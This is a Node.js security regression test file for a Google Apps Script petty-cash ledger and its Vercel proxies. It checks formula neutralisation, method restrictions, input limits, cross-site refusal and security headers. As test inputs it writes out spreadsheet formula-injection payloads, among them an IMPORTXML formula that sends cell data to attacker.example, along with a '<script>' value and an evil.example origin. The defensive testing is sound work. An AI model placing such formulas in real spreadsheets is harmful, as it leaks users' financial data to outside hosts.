'use strict';
/**
 * Security regression tests (first hardening batch).
 *
 * They run the real FormalCode.gs / Code.gs / formal-gas.js / test-gas.js in memory against fake
 * Google and Vercel objects.  No network access is used and nothing here can touch a real ledger.
 */
const assert = require('node:assert/strict');
const crypto = require('node:crypto');
const fs = require('node:fs');
const test = require('node:test');
const vm = require('node:vm');

// ---------- fake Google environment ----------
function taipeiToday() { return new Intl.DateTimeFormat('sv-SE', { timeZone: 'Asia/Taipei' }).format(new Date()); }

function loadGas(file, { apiKeyProperty, apiKey = 'TESTKEY', extraProps = {} } = {}) {
  const sheets = {};
  const written = []; // every value ever written to a cell by appendRow / setValues
  class Sheet {
    constructor(name) { this.name = name; this.rows = []; }
    getLastRow() { return this.rows.length; }
    getMaxRows() { return this.rows.length + 100; }
    getRange(r, c, nr, nc) {
      const self = this;
      return {
        getValues() { const out = []; for (let i = 0; i < nr; i++) { const row = self.rows[r - 1 + i] || []; const o = []; for (let j = 0; j < nc; j++) o.push(row[c - 1 + j] === undefined ? '' : row[c - 1 + j]); out.push(o); } return out; },
        setValues(v) { v.forEach((row, i) => { const t = (self.rows[r - 1 + i] = self.rows[r - 1 + i] || []); row.forEach((val, j) => { t[c - 1 + j] = val; written.push(val); }); }); },
        setNumberFormat() {},
      };
    }
    getDataRange() { const self = this; return { getValues() { return self.rows.map((r) => r.slice()); } }; }
    appendRow(arr) { this.rows.push(arr.slice()); arr.forEach((v) => written.push(v)); }
    getProtections() { return []; }
    protect() { return { setDescription() {}, setWarningOnly() {} }; }
  }
  const props = Object.assign({}, extraProps);
  if (apiKeyProperty) props[apiKeyProperty] = apiKey;
  const sandbox = {
    console,
    SpreadsheetApp: { ProtectionType: { SHEET: 'SHEET' }, openById: () => ({ getSheetByName: (n) => (sheets[n] = sheets[n] || new Sheet(n)) }) },
    PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => (props[k] === undefined ? null : props[k]) }) },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    Session: { getScriptTimeZone: () => 'Asia/Taipei' },
    Utilities: { getUuid: () => crypto.randomUUID(), formatDate: () => taipeiToday() },
    ContentService: { MimeType: { JSON: 'JSON' }, createTextOutput: (s) => ({ getContent() { return s; }, setMimeType() { return this; } }) },
  };
  vm.createContext(sandbox);
  vm.runInContext(fs.readFileSync(__dirname + '/' + file, 'utf8'), sandbox);
  return { sandbox, sheets, written, call: (payload, method = 'POST') => JSON.parse((method === 'GET' ? sandbox.doGet({ parameter: payload }) : sandbox.doPost({ postData: { contents: JSON.stringify(payload) } })).getContent()) };
}
const formal = () => loadGas('FormalCode.gs', { apiKeyProperty: 'FORMAL_API_KEY', extraProps: { FORMAL_SPREADSHEET_ID: 'FAKE' } });
const base = (o = {}) => Object.assign({ formalApiKey: 'TESTKEY', companyId: 'twbio', actorId: 'formal-user', requestId: 'r-' + crypto.randomUUID() }, o);
const expense = (o = {}) => base(Object.assign({ action: 'addDirectExpense', amount: 100, purpose: '文具', handlerId: 'Joan', receiptStatus: 'not_required', transactionDate: taipeiToday() }, o));
const dangerous = /^[=+\-@\t\r]/;

// ---------- 1. 公式中和 ----------
test('formal backend: text starting with = + - @ is never written to a cell as a formula', () => {
  const g = formal();
  const evil = ['=IMPORTXML("https://attacker.example/?d="&A2,"//a")', '=HYPERLINK("https://attacker.example","click")', '+SUM(1,1)', '-2+3', '@SUM(1)', '\t=1+1'];
  evil.forEach((p, i) => assert.equal(g.call(expense({ purpose: p, handlerId: i === 0 ? '=1+1' : 'Joan', receiptReference: '=CMD()' })).success, true));
  assert.equal(g.written.filter((v) => typeof v === 'string' && dangerous.test(v)).length, 0, 'a dangerous string reached a cell');
  assert.ok(g.written.includes("'" + evil[0]), 'the text must still be stored, only neutralised');
});

test('formal backend: editing a record also neutralises formulas (update path)', () => {
  const g = formal();
  const created = g.call(expense());
  const before = g.written.length;
  const r = g.call(base({ action: 'editTransaction', id: created.transaction.id, purpose: '=1+1', amount: 100, handlerId: 'Joan', transactionDate: taipeiToday(), receiptStatus: 'pending' }));
  assert.equal(r.success, true);
  assert.equal(g.written.slice(before).filter((v) => typeof v === 'string' && dangerous.test(v)).length, 0);
});

test('formal backend: ordinary values are not altered (dates, ids, numbers, negative differences)', () => {
  const g = formal();
  const r = g.call(expense({ purpose: '2026 年度文具', receiptReference: 'INV-0001' }));
  assert.equal(r.success, true);
  assert.equal(r.transaction.purpose, '2026 年度文具');
  assert.ok(g.written.includes('2026 年度文具') && g.written.includes('INV-0001'));
  assert.ok(g.written.every((v) => typeof v !== 'string' || !v.startsWith("'")), 'safe values must not get a prefix');
});

// ---------- 2. GET 只能讀取 ----------
test('formal backend: write actions are rejected over GET, read actions still work over GET', () => {
  const g = formal();
  const w = g.call(expense({ purpose: 'via-get' }), 'GET');
  assert.equal(w.success, false); assert.equal(w.error.code, 'method_not_allowed');
  assert.equal(g.written.length, 0, 'a GET must never write');
  for (const action of ['getHomeData', 'getRecords', 'getAudit', 'getHandlers']) {
    const r = g.call({ action, companyId: 'twbio', formalApiKey: 'TESTKEY' }, 'GET');
    assert.equal(r.success, true, action);
  }
});

test('test backend: write actions are rejected over GET and writes neutralise formulas', () => {
  const g = loadGas('Code.gs', { apiKeyProperty: 'V2_TEST_API_KEY', extraProps: { V2_TEST_SPREADSHEET_ID: 'FAKE' } });
  const w = g.call({ action: 'addDirectExpense', testApiKey: 'TESTKEY', companyId: 'company-a-test', amount: 1, purpose: 'x', handlerId: 'a', requestId: 'g1' }, 'GET');
  assert.equal(w.success, false); assert.equal(w.error.code, 'method_not_allowed');
  assert.equal(g.sandbox.encode_('=1+1'), "'=1+1");
  assert.equal(g.sandbox.encode_('正常文字'), '正常文字');
  assert.equal(g.sandbox.encode_(-5), -5);
});

// ---------- 3. 輸入驗證 ----------
test('formal backend: amount has an upper bound (9,999,999) and keeps rejecting bad numbers', () => {
  const g = formal();
  assert.equal(g.call(expense({ amount: 9999999 })).success, true);
  for (const bad of [10000000, 1e21, -1, 1.5, 'abc', null, '']) { const r = g.call(expense({ amount: bad })); assert.equal(r.success, false, String(bad)); assert.equal(r.error.code, 'validation_error'); }
});

test('formal backend: dates must be valid, formatted, and not in the future', () => {
  const g = formal();
  assert.equal(g.call(expense({ transactionDate: taipeiToday() })).success, true);
  assert.equal(g.call(expense({ transactionDate: new Date().toISOString() })).success, true);
  for (const bad of ['not-a-date', '2026-13-45', '2099-01-01', '2026/12/01', '12-01-2026', '']) {
    if (bad === '') continue; // empty means "use the server time"
    const r = g.call(expense({ transactionDate: bad })); assert.equal(r.success, false, bad); assert.equal(r.error.code, 'validation_error');
  }
  const c = g.call(expense());
  assert.equal(g.call(base({ action: 'editTransaction', id: c.transaction.id, transactionDate: 'not-a-date' })).success, false);
  assert.equal(g.call(base({ action: 'closePeriod', period: '2026-13' })).success, false);
  assert.equal(g.call(base({ action: 'closePeriod', period: 'abc' })).success, false);
});

test('formal backend: text fields have length limits', () => {
  const g = formal();
  assert.equal(g.call(expense({ purpose: 'A'.repeat(300) })).success, true);
  assert.equal(g.call(expense({ purpose: 'A'.repeat(301) })).success, false);
  assert.equal(g.call(expense({ handlerId: 'B'.repeat(51) })).success, false);
  assert.equal(g.call(expense({ receiptReference: 'C'.repeat(101) })).success, false);
  assert.equal(g.call(expense({ purpose: 'A'.repeat(100000) })).success, false);
});

test('formal backend: receipt status and count denominations are validated', () => {
  const g = formal();
  assert.equal(g.call(expense({ receiptStatus: 'pending' })).success, true);
  assert.equal(g.call(expense({ receiptStatus: '<script>' })).success, false);
  const count = (d) => g.call(base({ action: 'addCount', actualCash: 100, handlerId: 'Joan', reason: '例行盤點', denominations: d }));
  assert.equal(count({ 1000: 15, 100: 1 }).success, true);
  assert.equal(count({ abc: 1 }).success, false);
  assert.equal(count({ 100: -1 }).success, false);
  assert.equal(count({ 100: 1e9 }).success, false);
  assert.equal(count([1, 2, 3]).success, false);
  assert.equal(count(Object.fromEntries(Array.from({ length: 21 }, (_, i) => [String(i + 1), 1]))).success, false);
});

test('formal backend: existing guarantees still hold (auth, idempotency, company isolation, opening guard)', () => {
  const g = formal();
  assert.equal(g.call({ action: 'getHomeData', companyId: 'twbio' }).error.code, 'unauthorized_formal_request');
  const a = g.call(expense({ requestId: 'same' })), b = g.call(expense({ requestId: 'same' }));
  assert.equal(b.idempotent, true); assert.equal(a.transaction.id, b.transaction.id);
  assert.equal(g.call(expense({ companyId: 'nope' })).error.code, 'invalid_company');
  assert.equal(g.call(base({ action: 'addOpening', openingCash: 1 })).error.code, 'opening_conflict');
});

test('test backend: amount, text length and date limits', () => {
  const g = loadGas('Code.gs', { apiKeyProperty: 'V2_TEST_API_KEY', extraProps: { V2_TEST_SPREADSHEET_ID: 'FAKE' } });
  assert.throws(() => g.sandbox.requireAmount_(10000000, 'amount'), /exceed/);
  assert.equal(g.sandbox.requireAmount_(9999999, 'amount'), 9999999);
  assert.throws(() => g.sandbox.requireText_('x'.repeat(501), 'purpose'), /too long/);
  assert.throws(() => g.sandbox.normalizeDate_('2099-01-01'), /future/);
  assert.equal(g.sandbox.normalizeDate_(taipeiToday()), taipeiToday());
});

// ---------- 4. 代理層 ----------
function runProxy(file, env, { method = 'POST', headers = { 'content-type': 'application/json', host: 'app.example', origin: 'https://app.example' }, body, query = {} } = {}) {
  const saved = { ...process.env };
  Object.assign(process.env, env);
  const calls = [];
  const savedFetch = global.fetch;
  global.fetch = async (url, opts) => { calls.push({ url: String(url), opts }); return { ok: true, json: async () => ({ success: true }) }; };
  delete require.cache[require.resolve(__dirname + '/' + file)];
  const handler = require(__dirname + '/' + file);
  let status, json; const res = { status(s) { status = s; return this; }, json(j) { json = j; return this; } };
  return handler({ method, headers, body, query }, res).then(() => { process.env = saved; global.fetch = savedFetch; return { status, json, calls }; });
}
const FORMAL_ENV = { V2_FORMAL_ACCESS_ENABLED: 'true', V2_FORMAL_GAS_URL: 'https://upstream.invalid/exec', V2_FORMAL_GAS_KEY: 'SERVERKEY' };
const TEST_ENV = { V2_TEST_GAS_URL: 'https://upstream.invalid/exec', V2_TEST_GAS_KEY: 'SERVERKEY' };
for (const [file, env, write, read, label, keyField] of [['formal-gas.js', FORMAL_ENV, 'addDirectExpense', 'getHomeData', 'formal proxy', 'formalApiKey'], ['test-gas.js', TEST_ENV, 'addDirectExpense', 'getHomeData', 'test proxy', 'testApiKey']]) {
  test(`${label}: same-site JSON POST is forwarded with the server key`, { concurrency: false }, async () => {
    const r = await runProxy(file, env, { body: { action: write, companyId: 'x', [keyField]: 'ATTACKER' } });
    assert.equal(r.status, 200); assert.equal(r.calls.length, 1);
    const sent = JSON.parse(r.calls[0].opts.body);
    assert.equal(sent[keyField], 'SERVERKEY', 'the server key must overwrite whatever the browser sent');
  });
  test(`${label}: write actions over GET are refused and never forwarded`, { concurrency: false }, async () => {
    const r = await runProxy(file, env, { method: 'GET', headers: {}, query: { action: write, companyId: 'x' } });
    assert.equal(r.status, 405); assert.equal(r.calls.length, 0);
  });
  test(`${label}: read actions over GET still work`, { concurrency: false }, async () => {
    const r = await runProxy(file, env, { method: 'GET', headers: { host: 'app.example', 'sec-fetch-site': 'same-origin' }, query: { action: read, companyId: 'x' } });
    assert.equal(r.status, 200); assert.equal(r.calls.length, 1);
  });
  test(`${label}: non-JSON POST (HTML form / text/plain) is refused`, { concurrency: false }, async () => {
    for (const ct of ['text/plain', 'application/x-www-form-urlencoded', 'multipart/form-data', '']) {
      const r = await runProxy(file, env, { headers: { 'content-type': ct, host: 'app.example' }, body: JSON.stringify({ action: write }) });
      assert.equal(r.status, 415, ct); assert.equal(r.calls.length, 0);
    }
  });
  test(`${label}: cross-site requests are refused (Origin and Sec-Fetch-Site)`, { concurrency: false }, async () => {
    const a = await runProxy(file, env, { headers: { 'content-type': 'application/json', host: 'app.example', origin: 'https://evil.example' }, body: { action: write } });
    assert.equal(a.status, 403); assert.equal(a.calls.length, 0);
    const b = await runProxy(file, env, { headers: { 'content-type': 'application/json', host: 'app.example', 'sec-fetch-site': 'cross-site' }, body: { action: write } });
    assert.equal(b.status, 403);
    const c = await runProxy(file, env, { method: 'GET', headers: { host: 'app.example', 'sec-fetch-site': 'same-site' }, query: { action: read } });
    assert.equal(c.status, 403);
    const d = await runProxy(file, env, { headers: { 'content-type': 'application/json', host: 'app.example', origin: 'not a url' }, body: { action: write } });
    assert.equal(d.status, 403);
  });
  test(`${label}: unknown actions are still refused`, { concurrency: false }, async () => {
    const r = await runProxy(file, env, { body: { action: 'dropEverything' } });
    assert.equal(r.status, 400); assert.equal(r.calls.length, 0);
  });
}
test('formal proxy: environments without the formal switch (e.g. previews) stay closed', { concurrency: false }, async () => {
  const r = await runProxy('formal-gas.js', { ...FORMAL_ENV, V2_FORMAL_ACCESS_ENABLED: 'false' }, { body: { action: 'getHomeData' } });
  assert.equal(r.status, 503); assert.equal(r.calls.length, 0);
});

// ---------- 5. 安全標頭 ----------
test('vercel.json sends the security headers on every response', () => {
  const cfg = JSON.parse(fs.readFileSync(__dirname + '/vercel.json', 'utf8'));
  const rule = cfg.headers.find((h) => h.source === '/(.*)');
  assert.ok(rule, 'a catch-all header rule is required');
  const h = Object.fromEntries(rule.headers.map((x) => [x.key.toLowerCase(), x.value]));
  assert.equal(h['x-frame-options'], 'DENY');
  assert.equal(h['x-content-type-options'], 'nosniff');
  assert.match(h['referrer-policy'], /strict-origin|same-origin|no-referrer/);
  const csp = h['content-security-policy'];
  assert.match(csp, /default-src 'self'/); assert.match(csp, /frame-ancestors 'none'/);
  assert.match(csp, /connect-src 'self'/); assert.match(csp, /object-src 'none'/); assert.match(csp, /base-uri 'self'/); assert.match(csp, /form-action 'self'/);
  assert.doesNotMatch(csp, /https?:\/\//, 'the policy must not whitelist any external host');
  assert.doesNotMatch(csp, /script-src[^;]*\*/, 'no wildcard script source');
});

// ---------- 6. 前端與後端的契約沒有被弄壞 ----------
test('front end still uses JSON POST for writes and GET only for read actions', () => {
  const html = fs.readFileSync(__dirname + '/index.html', 'utf8');
  assert.match(html, /method:'POST',headers:\{'Content-Type':'application\/json'/);
  assert.match(html, /const actions=formalMode\?\['getHomeData','getRecords','getAudit','getHandlers'\]:\['getHomeData','getRecords','getAudit'\]/);
});
